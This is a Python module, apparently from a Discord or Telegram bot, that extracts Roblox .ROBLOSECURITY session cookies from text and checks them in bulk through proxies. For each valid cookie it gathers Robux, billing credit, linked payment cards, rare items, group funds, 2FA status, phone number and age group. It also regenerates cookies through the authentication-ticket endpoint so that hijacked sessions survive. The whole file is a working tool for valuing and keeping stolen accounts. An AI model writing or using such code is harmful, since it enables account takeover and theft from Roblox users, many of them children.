import asyncio
import logging
import re
from typing import Any

import aiohttp

from rob_bot.config import COOKIE_PATTERN, MAX_RETRY_ATTEMPTS, RARE_ITEMS

logger = logging.getLogger(__name__)

ROBLOX_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "application/json",
    "Content-Type": "application/json",
}


def extract_cookies(text: str) -> list[str]:
    return list(set(re.findall(COOKIE_PATTERN, text)))


async def _request(
    session: aiohttp.ClientSession,
    method: str,
    url: str,
    cookie: str | None = None,
    proxy: str | None = None,
    json_data: dict | None = None,
    retries: int = MAX_RETRY_ATTEMPTS,
) -> dict[str, Any] | None:
    headers = ROBLOX_HEADERS.copy()
    if cookie:
        headers["Cookie"] = f".ROBLOSECURITY={cookie}"

    for attempt in range(retries):
        try:
            kwargs: dict[str, Any] = {"headers": headers, "timeout": aiohttp.ClientTimeout(total=15)}
            if proxy:
                kwargs["proxy"] = proxy
            if json_data:
                kwargs["json"] = json_data

            async with session.request(method, url, **kwargs, allow_redirects=False) as resp:
                if resp.status == 429:
                    await asyncio.sleep(2 ** attempt)
                    continue
                if resp.status == 401:
                    return {"_status": 401, "_invalid": True}
                if resp.status == 403:
                    return {"_status": 403, "_banned": True}
                if resp.status == 200:
                    try:
                        data = await resp.json(content_type=None)
                    except Exception:
                        data = {}
                    data["_status"] = 200
                    data["_headers"] = dict(resp.headers)
                    return data
                if resp.status == 302:
                    return {"_status": 302, "_invalid": True}
                return {"_status": resp.status}
        except (aiohttp.ClientError, asyncio.TimeoutError):
            if attempt < retries - 1:
                await asyncio.sleep(1)
            continue
    return None


async def get_csrf_token(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str | None:
    headers = ROBLOX_HEADERS.copy()
    headers["Cookie"] = f".ROBLOSECURITY={cookie}"
    kwargs: dict[str, Any] = {"headers": headers, "timeout": aiohttp.ClientTimeout(total=10)}
    if proxy:
        kwargs["proxy"] = proxy
    try:
        async with session.post("https://auth.roblox.com/v2/logout", **kwargs) as resp:
            return resp.headers.get("X-CSRF-Token")
    except Exception:
        return None


async def validate_cookie(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> dict[str, Any] | None:
    result = await _request(
        session, "GET", "https://users.roblox.com/v1/users/authenticated",
        cookie=cookie, proxy=proxy,
    )
    if result and result.get("_status") == 200:
        return result
    return None


async def get_account_info(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> dict[str, Any] | None:
    return await _request(
        session, "GET", "https://www.roblox.com/my/settings/json",
        cookie=cookie, proxy=proxy,
    )


async def get_robux(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> int | None:
    data = await _request(
        session, "GET", f"https://economy.roblox.com/v1/users/{user_id}/currency",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("robux", 0)
    return None


async def get_billing(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> int | None:
    data = await _request(
        session, "GET", "https://billing.roblox.com/v1/credit",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("robuxAmount", 0)
    return None


async def get_transactions_year(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> dict[str, int]:
    data = await _request(
        session, "GET",
        f"https://economy.roblox.com/v2/users/{user_id}/transaction-totals?timeFrame=Year&transactionType=summary",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return {
            "pending": data.get("pendingRobuxTotal", 0),
            "donate_year": abs(data.get("outgoingRobuxTotal", 0)),
        }
    return {"pending": 0, "donate_year": 0}


async def get_rap(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> int:
    total_rap = 0
    cursor = ""
    while True:
        url = f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        data = await _request(session, "GET", url, cookie=cookie, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        for item in data.get("data", []):
            total_rap += item.get("recentAveragePrice", 0) or 0
        cursor = data.get("nextPageCursor", "")
        if not cursor:
            break
    return total_rap


async def get_cards(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> int:
    data = await _request(
        session, "GET", "https://apis.roblox.com/payments-gateway/v1/payment-profiles",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        if isinstance(data, list):
            return len(data)
        return 0
    return 0


async def get_gamepasses(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> list[dict[str, Any]]:
    passes = []
    start_id = ""
    while True:
        url = f"https://apis.roblox.com/game-passes/v1/users/{user_id}/game-passes?count=50"
        if start_id:
            url += f"&exclusiveStartId={start_id}"
        data = await _request(session, "GET", url, cookie=cookie, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        items = data.get("gamePasses", [])
        passes.extend(items)
        if len(items) < 50:
            break
        start_id = str(items[-1].get("gamePassId", ""))
        if not start_id:
            break
    return passes


async def get_badges(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> list[dict[str, Any]]:
    badges = []
    cursor = ""
    while True:
        url = f"https://badges.roblox.com/v1/users/{user_id}/badges?limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        data = await _request(session, "GET", url, cookie=cookie, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        badges.extend(data.get("data", []))
        cursor = data.get("nextPageCursor", "")
        if not cursor:
            break
    return badges


async def get_country(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str:
    data = await _request(
        session, "GET", "https://users.roblox.com/v1/users/authenticated/country-code",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("countryCode", "??")
    return "??"


async def get_user_details(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> dict[str, Any]:
    data = await _request(
        session, "GET", f"https://users.roblox.com/v1/users/{user_id}",
        proxy=proxy,
    )
    return data or {}


async def get_phone(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> dict[str, Any]:
    data = await _request(
        session, "GET", "https://accountinformation.roblox.com/v1/phone",
        cookie=cookie, proxy=proxy,
    )
    return data or {}


async def get_age_group(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str:
    data = await _request(
        session, "GET",
        "https://apis.roblox.com/user-settings-api/v1/account-insights/age-group",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        key = data.get("ageGroupTranslationKey", "")
        mapping = {
            "Label.AgeBandUnder13": "<13",
            "Label.AgeBandOver13": "13+",
            "Label.AgeBandUnder18": "<18",
            "Label.AgeBandOver18": "18+",
        }
        return mapping.get(key, key)
    return "??"


async def get_verified_age(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> bool:
    data = await _request(
        session, "GET",
        "https://apis.roblox.com/age-verification-service/v1/age-verification/verified-age",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("isVerified", False)
    return False


async def get_verified_voice(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> bool:
    data = await _request(
        session, "GET", "https://voice.roblox.com/v1/settings",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("isVerifiedForVoice", False)
    return False


async def get_friends_count(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> int:
    data = await _request(
        session, "GET", f"https://friends.roblox.com/v1/users/{user_id}/friends/count",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("count", 0)
    return 0


async def get_followers_count(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> int:
    data = await _request(
        session, "GET", f"https://friends.roblox.com/v1/users/{user_id}/followers/count",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("count", 0)
    return 0


async def get_followings_count(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> int:
    data = await _request(
        session, "GET", f"https://friends.roblox.com/v1/users/{user_id}/followings/count",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("count", 0)
    return 0


async def get_inventory_privacy(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str:
    data = await _request(
        session, "GET",
        "https://apis.roblox.com/user-settings-api/v1/user-settings/settings-and-options",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return str(data.get("whoCanSeeMyInventory", {}).get("currentValue", "??"))
    return "??"


async def get_trade_privacy(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str:
    data = await _request(
        session, "GET", "https://accountsettings.roblox.com/v1/trade-privacy",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("tradePrivacy", "??")
    return "??"


async def get_sessions(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> list[dict[str, Any]]:
    data = await _request(
        session, "GET",
        "https://apis.roblox.com/token-metadata-service/v1/sessions",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("sessions", [])
    return []


async def get_groups(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> list[dict[str, Any]]:
    data = await _request(
        session, "GET",
        f"https://groups.roblox.com/v1/users/{user_id}/groups/roles?includeLocked=true",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("data", [])
    return []


async def get_group_funds(
    session: aiohttp.ClientSession, group_id: int, cookie: str, proxy: str | None = None
) -> int:
    data = await _request(
        session, "GET", f"https://economy.roblox.com/v1/groups/{group_id}/currency",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("robux", 0)
    return 0


async def get_favorite_places(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> list[dict[str, Any]]:
    data = await _request(
        session, "GET",
        f"https://games.roblox.com/v2/users/{user_id}/favorite/games?limit=50",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("data", [])
    return []


async def get_weekly_playtime(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> list[dict[str, Any]]:
    data = await _request(
        session, "GET",
        "https://apis.roblox.com/parental-controls-api/v1/parental-controls/get-top-weekly-screentime-by-universe",
        cookie=cookie, proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("data", []) if isinstance(data.get("data"), list) else []
    return []


async def get_bundles(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> list[dict[str, Any]]:
    bundles = []
    cursor = ""
    while True:
        url = f"https://catalog.roblox.com/v1/users/{user_id}/bundles/1?limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        data = await _request(session, "GET", url, cookie=cookie, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        bundles.extend(data.get("data", []))
        cursor = data.get("nextPageCursor", "")
        if not cursor:
            break
    return bundles


async def get_roblox_badges(
    session: aiohttp.ClientSession, user_id: int, proxy: str | None = None
) -> list[str]:
    data = await _request(
        session, "GET",
        f"https://accountinformation.roblox.com/v1/users/{user_id}/roblox-badges",
        proxy=proxy,
    )
    if data and data.get("_status") == 200 and isinstance(data, list):
        return [b.get("name", "") for b in data]
    return []


async def check_rare_items(
    session: aiohttp.ClientSession, user_id: int, cookie: str, proxy: str | None = None
) -> list[str]:
    found = []
    for name, asset_id in RARE_ITEMS.items():
        data = await _request(
            session, "GET",
            f"https://inventory.roblox.com/v1/users/{user_id}/items/Asset/{asset_id}",
            cookie=cookie, proxy=proxy,
        )
        if data and data.get("_status") == 200:
            items = data.get("data", [])
            if items:
                found.append(name)
    return found


async def get_universe_id(
    session: aiohttp.ClientSession, place_id: int, proxy: str | None = None
) -> int | None:
    data = await _request(
        session, "GET",
        f"https://apis.roblox.com/universes/v1/places/{place_id}/universe",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return data.get("universeId")
    return None


async def get_game_badges(
    session: aiohttp.ClientSession, universe_id: int, proxy: str | None = None
) -> list[dict[str, Any]]:
    badges = []
    cursor = ""
    while True:
        url = f"https://badges.roblox.com/v1/universes/{universe_id}/badges?limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        data = await _request(session, "GET", url, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        badges.extend(data.get("data", []))
        cursor = data.get("nextPageCursor", "")
        if not cursor:
            break
    return badges


async def get_game_gamepasses(
    session: aiohttp.ClientSession, universe_id: int, proxy: str | None = None
) -> list[dict[str, Any]]:
    passes = []
    page_token = ""
    while True:
        url = f"https://apis.roblox.com/game-passes/v1/universes/{universe_id}/game-passes?pageSize=50"
        if page_token:
            url += f"&pageToken={page_token}"
        data = await _request(session, "GET", url, proxy=proxy)
        if not data or data.get("_status") != 200:
            break
        passes.extend(data.get("gamePasses", []))
        page_token = data.get("nextPageToken", "")
        if not page_token:
            break
    return passes


async def check_user_badges(
    session: aiohttp.ClientSession, user_id: int, badge_ids: list[int], proxy: str | None = None
) -> list[int]:
    if not badge_ids:
        return []
    ids_str = ",".join(str(bid) for bid in badge_ids[:100])
    data = await _request(
        session, "GET",
        f"https://badges.roblox.com/v1/users/{user_id}/badges/awarded-dates?badgeIds={ids_str}",
        proxy=proxy,
    )
    if data and data.get("_status") == 200:
        return [item.get("badgeId") for item in data.get("data", [])]
    return []


async def get_auth_ticket(
    session: aiohttp.ClientSession, cookie: str, csrf_token: str, proxy: str | None = None
) -> str | None:
    headers = ROBLOX_HEADERS.copy()
    headers["Cookie"] = f".ROBLOSECURITY={cookie}"
    headers["X-CSRF-Token"] = csrf_token
    kwargs: dict[str, Any] = {"headers": headers, "timeout": aiohttp.ClientTimeout(total=10)}
    if proxy:
        kwargs["proxy"] = proxy
    try:
        async with session.post(
            "https://auth.roblox.com/v1/authentication-ticket", **kwargs
        ) as resp:
            return resp.headers.get("rbx-authentication-ticket")
    except Exception:
        return None


async def redeem_auth_ticket(
    session: aiohttp.ClientSession, ticket: str, proxy: str | None = None
) -> str | None:
    headers = ROBLOX_HEADERS.copy()
    headers["rbxauthenticationnegotiation"] = "1"
    kwargs: dict[str, Any] = {
        "headers": headers,
        "json": {"authenticationTicket": ticket},
        "timeout": aiohttp.ClientTimeout(total=10),
    }
    if proxy:
        kwargs["proxy"] = proxy
    try:
        async with session.post(
            "https://auth.roblox.com/v1/authentication-ticket/redeem", **kwargs
        ) as resp:
            cookies = resp.headers.getall("Set-Cookie", [])
            for c in cookies:
                if ".ROBLOSECURITY=" in c:
                    match = re.search(r'\.ROBLOSECURITY=([^;]+)', c)
                    if match:
                        return match.group(1)
    except Exception:
        pass
    return None


async def refresh_cookie(
    session: aiohttp.ClientSession, cookie: str, proxy: str | None = None
) -> str | None:
    csrf = await get_csrf_token(session, cookie, proxy)
    if not csrf:
        return None
    ticket = await get_auth_ticket(session, cookie, csrf, proxy)
    if not ticket:
        return None
    new_cookie = await redeem_auth_ticket(session, ticket, proxy)
    return new_cookie


async def full_cookie_check(
    session: aiohttp.ClientSession,
    cookie: str,
    params: dict[str, bool],
    proxy: str | None = None,
) -> dict[str, Any] | None:
    auth = await validate_cookie(session, cookie, proxy)
    if not auth:
        return None

    user_id = auth.get("id", 0)
    username = auth.get("name", "Unknown")
    display_name = auth.get("displayName", username)

    result: dict[str, Any] = {
        "valid": True,
        "user_id": user_id,
        "username": username,
        "display_name": display_name,
        "cookie_short": cookie[:20] + "...",
    }

    info = await get_account_info(session, cookie, proxy)
    if info and info.get("_status") == 200:
        result["premium"] = info.get("IsPremium", False)
        result["can_trade"] = info.get("CanTrade", False)
        result["email_set"] = info.get("MyAccountSecurityModel", {}).get("IsEmailSet", False)
        result["email_verified"] = info.get("MyAccountSecurityModel", {}).get("IsEmailVerified", False)
        result["twofa"] = info.get("MyAccountSecurityModel", {}).get("IsTwoStepEnabled", False)
        result["pin"] = info.get("IsAccountPinEnabled", False)
        result["above_13"] = info.get("UserAbove13", False)

    tasks: list[tuple[str, Any]] = []

    if params.get("balance"):
        tasks.append(("robux", get_robux(session, user_id, cookie, proxy)))
    if params.get("billing"):
        tasks.append(("billing", get_billing(session, cookie, proxy)))
    if params.get("pending") or params.get("donate_year"):
        tasks.append(("transactions", get_transactions_year(session, user_id, cookie, proxy)))
    if params.get("rap"):
        tasks.append(("rap", get_rap(session, user_id, cookie, proxy)))
    if params.get("cards"):
        tasks.append(("cards", get_cards(session, cookie, proxy)))
    if params.get("country"):
        tasks.append(("country", get_country(session, cookie, proxy)))
    if params.get("phone"):
        tasks.append(("phone_info", get_phone(session, cookie, proxy)))
    if params.get("age_group"):
        tasks.append(("age_group", get_age_group(session, cookie, proxy)))
    if params.get("verified_age"):
        tasks.append(("verified_age", get_verified_age(session, cookie, proxy)))
    if params.get("verified_voice"):
        tasks.append(("verified_voice", get_verified_voice(session, cookie, proxy)))
    if params.get("friends"):
        tasks.append(("friends", get_friends_count(session, user_id, proxy)))
    if params.get("followers"):
        tasks.append(("followers", get_followers_count(session, user_id, proxy)))
    if params.get("inventory_privacy"):
        tasks.append(("inventory_privacy", get_inventory_privacy(session, cookie, proxy)))
    if params.get("trade_privacy"):
        tasks.append(("trade_privacy", get_trade_privacy(session, cookie, proxy)))
    if params.get("sessions"):
        tasks.append(("sessions_list", get_sessions(session, cookie, proxy)))
    if params.get("group_balance"):
        tasks.append(("groups", get_groups(session, user_id, proxy)))
    if params.get("favorite_places"):
        tasks.append(("favorite_places", get_favorite_places(session, user_id, proxy)))
    if params.get("weekly_playtime"):
        tasks.append(("weekly_playtime", get_weekly_playtime(session, cookie, proxy)))
    if params.get("bundles"):
        tasks.append(("bundles", get_bundles(session, user_id, cookie, proxy)))
    if params.get("rare_items"):
        tasks.append(("rare_items", check_rare_items(session, user_id, cookie, proxy)))
    if params.get("gamepasses"):
        tasks.append(("gamepasses", get_gamepasses(session, user_id, cookie, proxy)))
    if params.get("badges"):
        tasks.append(("badges_list", get_badges(session, user_id, cookie, proxy)))
    if params.get("registration_date"):
        tasks.append(("user_details", get_user_details(session, user_id, proxy)))

    if tasks:
        names = [t[0] for t in tasks]
        coros = [t[1] for t in tasks]
        results = await asyncio.gather(*coros, return_exceptions=True)
        for name, val in zip(names, results):
            if isinstance(val, Exception):
                logger.warning("Error fetching %s: %s", name, val)
                continue
            if name == "transactions":
                result["pending"] = val.get("pending", 0) if isinstance(val, dict) else 0
                result["donate_year"] = val.get("donate_year", 0) if isinstance(val, dict) else 0
            elif name == "phone_info":
                result["phone"] = val.get("phone", "N/A") if isinstance(val, dict) else "N/A"
            elif name == "sessions_list":
                result["sessions_count"] = len(val) if isinstance(val, list) else 0
            elif name == "groups":
                if isinstance(val, list):
                    result["groups_count"] = len(val)
                    owned = [g for g in val if g.get("role", {}).get("rank") == 255]
                    result["groups_owned"] = len(owned)
                    total_funds = 0
                    for g in owned:
                        gid = g.get("group", {}).get("id")
                        if gid:
                            funds = await get_group_funds(session, gid, cookie, proxy)
                            total_funds += funds
                    result["groups_funds"] = total_funds
            elif name == "gamepasses":
                result["gamepasses_list"] = val if isinstance(val, list) else []
                result["gamepasses_count"] = len(result["gamepasses_list"])
            elif name == "badges_list":
                result["badges_list"] = val if isinstance(val, list) else []
                result["badges_count"] = len(result["badges_list"])
            elif name == "rare_items":
                result["rare_items"] = val if isinstance(val, list) else []
            elif name == "bundles":
                result["bundles_count"] = len(val) if isinstance(val, list) else 0
            elif name == "favorite_places":
                result["favorite_places"] = val if isinstance(val, list) else []
            elif name == "weekly_playtime":
                result["weekly_playtime"] = val if isinstance(val, list) else []
            elif name == "user_details":
                if isinstance(val, dict):
                    result["created"] = val.get("created", "??")
                    result["description"] = val.get("description", "")
            else:
                result[name] = val

    return result
